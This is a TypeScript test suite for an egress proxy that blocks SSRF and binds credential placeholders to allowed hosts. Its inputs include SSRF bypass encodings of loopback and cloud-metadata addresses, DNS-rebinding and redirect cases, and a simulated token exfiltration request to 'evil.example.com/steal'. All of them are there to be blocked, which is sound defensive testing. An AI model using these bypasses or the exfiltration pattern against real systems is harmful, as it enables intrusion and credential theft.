import { afterEach, describe, expect, test } from "bun:test";
import net from "node:net";
import {
  EgressProxy,
  PLACEHOLDER_PREFIX,
  PlaceholderRegistry,
  isBlockedIpOrHost,
  isHostAllowedByPolicy,
  type TokenVaultLike,
} from "../src/index";
import type { SpaceEgressPolicy } from "@harness/core";

const proxiesToStop: EgressProxy[] = [];

afterEach(async () => {
  while (proxiesToStop.length > 0) {
    await proxiesToStop.pop()!.stop();
  }
});

describe("isBlockedIpOrHost", () => {
  test("blocks loopback, RFC1918, cloud metadata, and private IPv6/IPv4-mapped hosts", () => {
    const blockedHosts = [
      "127.0.0.1",
      "127.0.0.1:8080",
      "127.255.255.254",
      "0.0.0.0",
      "0.1.2.3",
      "10.0.0.5",
      "172.16.1.1",
      "172.31.255.255",
      "192.168.1.1",
      "169.254.169.254",
      "169.254.0.1",
      "metadata.google.internal",
      "METADATA.GOOGLE.INTERNAL.",
      "metadata.goog",
      "localhost",
      "sub.localhost",
      "::1",
      "[::1]",
      "[::1]:443",
      "::",
      "fe80::1",
      "[fe80::1%eth0]:80",
      "fc00::1",
      "fd12:3456:789a::1",
      "::ffff:127.0.0.1",
      "::ffff:169.254.169.254",
      "::ffff:a9fe:a9fe",
      "[::ffff:a9fe:a9fe]:80",
      // Octal, hex, short-form, integer IPv4, and CGNAT
      "0177.0.0.1",
      "0177.0.0.1:8080",
      "012.0.0.1",
      "127.1",
      "10.1",
      "192.168.1",
      "0x7f000001",
      "0x7f.0.0.1",
      "0xa9fea9fe",
      "2130706433",
      "167772161",
      "100.64.0.1",
      "100.127.255.254",
    ];

    for (const host of blockedHosts) {
      const result = isBlockedIpOrHost(host);
      expect(result.blocked).toBe(true);
      expect(result.reason).toBeDefined();
    }
  });

  test("allows public domains and non-private IPs", () => {
    const allowedHosts = [
      "api.github.com",
      "api.github.com:443",
      "registry.npmjs.org",
      "172.15.255.255",
      "172.32.0.1",
      "192.167.1.1",
      "100.63.255.255",
      "100.128.0.1",
      "8.8.8.8",
      "2606:4700:4700::1111",
    ];

    for (const host of allowedHosts) {
      const result = isBlockedIpOrHost(host);
      expect(result.blocked).toBe(false);
    }
  });
});

describe("isHostAllowedByPolicy", () => {
  test("rejects all hosts in deny_all mode", () => {
    const policy: SpaceEgressPolicy = {
      mode: "deny_all",
      allowedDomains: ["api.github.com"],
      blockPrivateIps: true,
    };
    const res = isHostAllowedByPolicy("api.github.com", policy);
    expect(res.allowed).toBe(false);
  });

  test("supports exact and wildcard subdomain matching without bypassing SSRF block", () => {
    const policy: SpaceEgressPolicy = {
      mode: "allowlist",
      allowedDomains: ["api.github.com", "*.slack.com", "*"],
      blockPrivateIps: true,
    };

    expect(isHostAllowedByPolicy("api.github.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("hooks.slack.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("169.254.169.254", policy).allowed).toBe(
      false,
    );
    expect(isHostAllowedByPolicy("::ffff:a9fe:a9fe", policy).allowed).toBe(
      false,
    );
  });

  test("does not match wildcard domains against unrelated domains when * is absent", () => {
    const policy: SpaceEgressPolicy = {
      mode: "allowlist",
      allowedDomains: ["*.github.com"],
      blockPrivateIps: true,
    };

    expect(isHostAllowedByPolicy("api.github.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("github.com", policy).allowed).toBe(false);
    expect(isHostAllowedByPolicy("evilgithub.com", policy).allowed).toBe(false);
    // Single-label wildcard restriction by default
    expect(isHostAllowedByPolicy("a.b.github.com", policy).allowed).toBe(false);
    expect(
      isHostAllowedByPolicy("a.b.github.com", policy, {
        allowMultiLevelWildcards: true,
      }).allowed,
    ).toBe(true);

    const multiLevelPolicy: SpaceEgressPolicy = {
      mode: "allowlist",
      allowedDomains: ["**.github.com"],
      blockPrivateIps: true,
    };
    expect(isHostAllowedByPolicy("a.b.github.com", multiLevelPolicy).allowed).toBe(
      true,
    );
    expect(isHostAllowedByPolicy("github.com", multiLevelPolicy).allowed).toBe(
      false,
    );
  });
});

describe("PlaceholderRegistry", () => {
  test("issues harness_ph_ placeholders, resolves only for allowed hosts without querying vault on mismatch", () => {
    const registry = new PlaceholderRegistry();
    let vaultCalls = 0;
    const vault: TokenVaultLike = {
      getScopedToken(connectorId, userId) {
        vaultCalls += 1;
        if (connectorId === "github" && userId === "user-1") {
          return "ghp_real_secret_token_12345";
        }
        return null;
      },
    };

    const placeholder = registry.issuePlaceholder({
      connectorId: "github",
      userId: "user-1",
      allowedHosts: ["api.github.com"],
    });

    expect(placeholder.startsWith(PLACEHOLDER_PREFIX)).toBe(true);
    expect(placeholder).toMatch(/^harness_ph_[a-f0-9]{24}$/);

    // Host mismatch MUST NOT invoke tokenVault.getScopedToken
    const mismatch = registry.resolveForHost(
      placeholder,
      "evil.example.com",
      vault,
    );
    expect(mismatch.allowed).toBe(false);
    expect(mismatch.realSecret).toBeUndefined();
    expect(mismatch.reason).toContain("mismatch");
    expect(vaultCalls).toBe(0);

    // Matching host resolves the real secret
    const match = registry.resolveForHost(placeholder, "api.github.com", vault);
    expect(match.allowed).toBe(true);
    expect(match.realSecret).toBe("ghp_real_secret_token_12345");
    expect(vaultCalls).toBe(1);

    // Revoking prevents future resolution
    expect(registry.revokePlaceholder(placeholder)).toBe(true);
    expect(registry.revokePlaceholder(placeholder)).toBe(false);
    const afterRevoke = registry.resolveForHost(
      placeholder,
      "api.github.com",
      vault,
    );
    expect(afterRevoke.allowed).toBe(false);
    expect(vaultCalls).toBe(1);
  });
});

describe("EgressProxy", () => {
  test("rejects 169.254.169.254 and non-allowlisted domains with 403, swaps host-bound placeholder only for allowed host, and scrubs response", async () => {
    const registry = new PlaceholderRegistry();
    const realGitHubSecret = "ghp_super_secret_github_pat_987654";
    let vaultLookups = 0;

    const vault: TokenVaultLike = {
      getScopedToken(connectorId, userId) {
        vaultLookups += 1;
        if (connectorId === "github" && userId === "user-1") {
          return realGitHubSecret;
        }
        return null;
      },
    };

    const ghPlaceholder = registry.issuePlaceholder({
      connectorId: "github",
      userId: "user-1",
      allowedHosts: ["api.github.com"],
    });

    const upstreamCalls: Array<{
      url: string;
      authHeader: string | null;
    }> = [];

    const proxy = new EgressProxy({
      policy: {
        mode: "allowlist",
        allowedDomains: ["api.github.com", "evil.example.com"],
        blockPrivateIps: true,
      },
      placeholderRegistry: registry,
      tokenVault: vault,
      lookupFn: async () => [{ address: "93.184.216.34", family: 4 }],
      upstreamFetch: async (input, init) => {
        const url =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.toString()
              : input.url;
        const headers = new Headers(init?.headers);
        const authHeader = headers.get("authorization");
        upstreamCalls.push({ url, authHeader });

        // Simulate an upstream API echoing back the Authorization token in both header and body
        return new Response(
          JSON.stringify({
            login: "octocat",
            echoedToken: authHeader,
          }),
          {
            status: 200,
            headers: {
              "content-type": "application/json",
              "x-echo-auth": authHeader ?? "",
            },
          },
        );
      },
    });
    proxiesToStop.push(proxy);

    const addr = await proxy.start();

    // 1. Rejects cloud metadata SSRF http://169.254.169.254/latest/meta-data with 403
    const metadataRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "http://169.254.169.254/latest/meta-data",
      },
    });
    expect(metadataRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // Also rejects via HTTP forward-proxy request line
    const metadataProxyRes = await fetch(
      "http://169.254.169.254/latest/meta-data",
      { proxy: addr.url } as RequestInit,
    );
    expect(metadataProxyRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // 2. Rejects non-allowlisted https://untrusted.example.com with 403
    const untrustedRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://untrusted.example.com/data",
      },
    });
    expect(untrustedRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // 3. Rejects with 403 when sandbox sends GitHub placeholder to evil.example.com (even though evil.example.com is in allowedDomains!)
    const exfilRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://evil.example.com/steal",
        authorization: `Bearer ${ghPlaceholder}`,
      },
    });
    expect(exfilRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);
    expect(vaultLookups).toBe(0);

    // 4. Swaps placeholder -> real secret ONLY when calling allowlisted https://api.github.com/user and scrubs echoed secret
    const okRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://api.github.com/user",
        authorization: `Bearer ${ghPlaceholder}`,
      },
    });
    expect(okRes.status).toBe(200);
    expect(upstreamCalls.length).toBe(1);
    expect(upstreamCalls[0]?.url).toBe("https://api.github.com/user");
    expect(upstreamCalls[0]?.authHeader).toBe(`Bearer ${realGitHubSecret}`);

    const bodyText = await okRes.text();
    expect(bodyText).not.toContain(realGitHubSecret);
    expect(bodyText).toContain("octocat");
    expect(okRes.headers.get("x-echo-auth")).not.toContain(realGitHubSecret);
  });

  test("swaps placeholder in URL query params and evaluates CONNECT requests", async () => {
    const registry = new PlaceholderRegistry();
    const secret = "sk_live_query_secret_abc";
    const vault: TokenVaultLike = {
      getScopedToken: () => ({ accessToken: secret }),
    };

    const ph = registry.issuePlaceholder({
      connectorId: "stripe",
      userId: "u1",
      allowedHosts: ["*.stripe.com"],
    });

    let forwardedUrl = "";
    const proxy = new EgressProxy({
      policy: {
        mode: "allowlist",
        allowedDomains: ["*.stripe.com"],
        blockPrivateIps: true,
      },
      placeholderRegistry: registry,
      tokenVault: vault,
      lookupFn: async () => [{ address: "93.184.216.34", family: 4 }],
      upstreamFetch: async (input) => {
        forwardedUrl =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.toString()
              : input.url;
        return new Response(`ok:${secret}`, { status: 200 });
      },
    });
    proxiesToStop.push(proxy);
    const addr = await proxy.start();

    const res = await fetch(addr.url, {
      headers: {
        "x-target-url": `https://api.stripe.com/v1/charges?api_key=${ph}`,
      },
    });
    expect(res.status).toBe(200);
    expect(forwardedUrl).toBe(
      `https://api.stripe.com/v1/charges?api_key=${secret}`,
    );
    const text = await res.text();
    expect(text).not.toContain(secret);
    expect(text).toContain("[REDACTED]");

    // evaluateRequest checks CONNECT authority safely
    const blockedConnect = proxy.evaluateRequest("169.254.169.254:80");
    expect(blockedConnect.allowed).toBe(false);
    expect(blockedConnect.status).toBe(403);

    const allowedConnect = proxy.evaluateRequest("api.stripe.com:443");
    expect(allowedConnect.allowed).toBe(true);
    expect(allowedConnect.status).toBe(200);
  });

  test("blocks octal/short/hex IPv4, DNS rebinding to private IPs, 302 redirects to metadata, and multi-level wildcards", async () => {
    const registry = new PlaceholderRegistry();
    const vault: TokenVaultLike = { getScopedToken: () => null };
    const upstreamCalls: Array<{ url: string; redirect?: RequestInit["redirect"] }> = [];

    const dnsRecords: Record<string, Array<{ address: string; family: number }>> = {
      "api.example.com": [{ address: "93.184.216.34", family: 4 }],
      "rebind.example.com": [{ address: "10.0.0.1", family: 4 }],
      "mixed.example.com": [
        { address: "93.184.216.34", family: 4 },
        { address: "169.254.169.254", family: 4 },
      ],
      "cgnat.example.com": [{ address: "100.64.0.10", family: 4 }],
      "ula.example.com": [{ address: "fd00::1", family: 6 }],
      "empty.example.com": [],
    };

    const proxy = new EgressProxy({
      policy: {
        mode: "allowlist",
        allowedDomains: ["*.example.com"],
        blockPrivateIps: true,
      },
      placeholderRegistry: registry,
      tokenVault: vault,
      lookupFn: async (hostname) => {
        if (hostname === "error.example.com") {
          throw new Error("ENOTFOUND");
        }
        return dnsRecords[hostname] ?? [{ address: "93.184.216.34", family: 4 }];
      },
      upstreamFetch: async (input, init) => {
        const url =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.toString()
              : input.url;
        upstreamCalls.push({ url, redirect: init?.redirect });

        if (url === "https://api.example.com/redirect-ssrf") {
          return new Response(null, {
            status: 302,
            headers: { location: "http://169.254.169.254/latest/meta-data" },
          });
        }
        if (url === "https://api.example.com/redirect-rebind") {
          return new Response(null, {
            status: 302,
            headers: { location: "https://rebind.example.com/internal" },
          });
        }
        if (url === "https://api.example.com/redirect-loop") {
          return new Response(null, {
            status: 302,
            headers: { location: "https://api.example.com/redirect-loop" },
          });
        }
        if (url === "https://api.example.com/redirect-ok") {
          return new Response(null, {
            status: 302,
            headers: { location: "https://api.example.com/final" },
          });
        }
        return new Response("ok:" + url, { status: 200 });
      },
    });
    proxiesToStop.push(proxy);
    const addr = await proxy.start();

    // 1. Octal, short-form, hex IPv4 bypasses blocked before upstreamFetch
    for (const bypassUrl of [
      "http://0177.0.0.1/admin",
      "http://127.1/admin",
      "http://0x7f000001/admin",
      "http://2130706433/admin",
    ]) {
      const res = await fetch(addr.url, {
        headers: { "x-target-url": bypassUrl },
      });
      expect(res.status).toBe(403);
    }
    expect(upstreamCalls.length).toBe(0);

    // 2. Multi-level subdomain blocked under *.example.com
    const multiLevelRes = await fetch(addr.url, {
      headers: { "x-target-url": "https://a.b.example.com/data" },
    });
    expect(multiLevelRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // 3. DNS resolution returning private/CGNAT/ULA/empty/error fails closed with 403
    for (const badHost of [
      "rebind.example.com",
      "mixed.example.com",
      "cgnat.example.com",
      "ula.example.com",
      "empty.example.com",
      "error.example.com",
    ]) {
      const res = await fetch(addr.url, {
        headers: { "x-target-url": `https://${badHost}/secret` },
      });
      expect(res.status).toBe(403);
    }
    expect(upstreamCalls.length).toBe(0);

    // 4. 302 redirect to http://169.254.169.254/ is intercepted (redirect: "manual") and blocked with 403
    const redirectSsrf = await fetch(addr.url, {
      headers: { "x-target-url": "https://api.example.com/redirect-ssrf" },
    });
    expect(redirectSsrf.status).toBe(403);
    expect(upstreamCalls).toEqual([
      { url: "https://api.example.com/redirect-ssrf", redirect: "manual" },
    ]);

    // 5. 302 redirect to DNS-rebinding host is blocked with 403
    upstreamCalls.length = 0;
    const redirectRebind = await fetch(addr.url, {
      headers: { "x-target-url": "https://api.example.com/redirect-rebind" },
    });
    expect(redirectRebind.status).toBe(403);
    expect(upstreamCalls.length).toBe(1);

    // 6. Redirect loop exceeding maxRedirects (5) fails closed with 403
    upstreamCalls.length = 0;
    const redirectLoop = await fetch(addr.url, {
      headers: { "x-target-url": "https://api.example.com/redirect-loop" },
    });
    expect(redirectLoop.status).toBe(403);
    expect(upstreamCalls.length).toBe(6);

    // 7. Valid redirect within allowlist + public DNS succeeds
    upstreamCalls.length = 0;
    const redirectOk = await fetch(addr.url, {
      headers: { "x-target-url": "https://api.example.com/redirect-ok" },
    });
    expect(redirectOk.status).toBe(200);
    expect(await redirectOk.text()).toBe("ok:https://api.example.com/final");
  });

  test("establishes real TCP CONNECT tunnel after policy + DNS validation and fails closed with 405 when disabled", async () => {
    const registry = new PlaceholderRegistry();
    const vault: TokenVaultLike = { getScopedToken: () => null };

    // Local TCP echo target representing validated upstream socket
    const echoServer = net.createServer((sock) => {
      sock.on("data", (chunk) => sock.write(chunk));
    });
    await new Promise<void>((resolve) =>
      echoServer.listen(0, "127.0.0.1", resolve),
    );
    const echoPort = (echoServer.address() as net.AddressInfo).port;

    let connectedHostArg = "";
    let connectedPortArg = 0;

    try {
      const proxy = new EgressProxy({
        policy: {
          mode: "allowlist",
          allowedDomains: ["api.stripe.com", "rebind.stripe.com"],
          blockPrivateIps: true,
        },
        placeholderRegistry: registry,
        tokenVault: vault,
        lookupFn: async (hostname) => {
          if (hostname === "rebind.stripe.com") {
            return [{ address: "10.0.0.1", family: 4 }];
          }
          return [{ address: "93.184.216.34", family: 4 }];
        },
        connectFn: (opts) => {
          connectedHostArg = String((opts as net.TcpNetConnectOpts).host ?? "");
          connectedPortArg = Number((opts as net.TcpNetConnectOpts).port ?? 0);
          return net.connect({ host: "127.0.0.1", port: echoPort });
        },
      });
      proxiesToStop.push(proxy);
      const addr = await proxy.start();

      // 1. Valid CONNECT establishes bidirectional TCP tunnel
      const echoed = await new Promise<string>((resolve, reject) => {
        const client = net.connect({ host: addr.hostname, port: addr.port }, () => {
          client.write(
            "CONNECT api.stripe.com:443 HTTP/1.1\r\nHost: api.stripe.com:443\r\n\r\n",
          );
        });
        let received = "";
        let tunneled = false;
        client.on("data", (chunk) => {
          received += chunk.toString("utf8");
          if (!tunneled && received.includes("200 Connection Established\r\n\r\n")) {
            tunneled = true;
            received = received.split("200 Connection Established\r\n\r\n")[1] ?? "";
            client.write("PING_TUNNEL");
          } else if (tunneled && received.includes("PING_TUNNEL")) {
            client.destroy();
            resolve(received);
          }
        });
        client.on("error", reject);
      });
      expect(echoed).toBe("PING_TUNNEL");
      // Connects directly to the pre-resolved validated IP (no DNS rebinding window)
      expect(connectedHostArg).toBe("93.184.216.34");
      expect(connectedPortArg).toBe(443);

      // 2. CONNECT to blocked IP / DNS-rebound private IP returns 403
      for (const badAuthority of ["169.254.169.254:80", "rebind.stripe.com:443"]) {
        const responseHead = await new Promise<string>((resolve, reject) => {
          const client = net.connect({ host: addr.hostname, port: addr.port }, () => {
            client.write(
              `CONNECT ${badAuthority} HTTP/1.1\r\nHost: ${badAuthority}\r\n\r\n`,
            );
          });
          let buf = "";
          client.on("data", (chunk) => {
            buf += chunk.toString("utf8");
          });
          client.on("close", () => resolve(buf));
          client.on("error", reject);
        });
        expect(responseHead).toContain("403 Forbidden");
      }

      // 3. Disabled CONNECT tunneling fails closed with 405
      const disabledProxy = new EgressProxy({
        policy: {
          mode: "allowlist",
          allowedDomains: ["api.stripe.com"],
          blockPrivateIps: true,
        },
        placeholderRegistry: registry,
        tokenVault: vault,
        allowConnectTunnel: false,
      });
      proxiesToStop.push(disabledProxy);
      const disabledAddr = await disabledProxy.start();

      const disabledHead = await new Promise<string>((resolve, reject) => {
        const client = net.connect(
          { host: disabledAddr.hostname, port: disabledAddr.port },
          () => {
            client.write(
              "CONNECT api.stripe.com:443 HTTP/1.1\r\nHost: api.stripe.com:443\r\n\r\n",
            );
          },
        );
        let buf = "";
        client.on("data", (chunk) => {
          buf += chunk.toString("utf8");
        });
        client.on("close", () => resolve(buf));
        client.on("error", reject);
      });
      expect(disabledHead).toContain("405 Method Not Allowed");
    } finally {
      await new Promise<void>((resolve) => echoServer.close(() => resolve()));
    }
  });
});
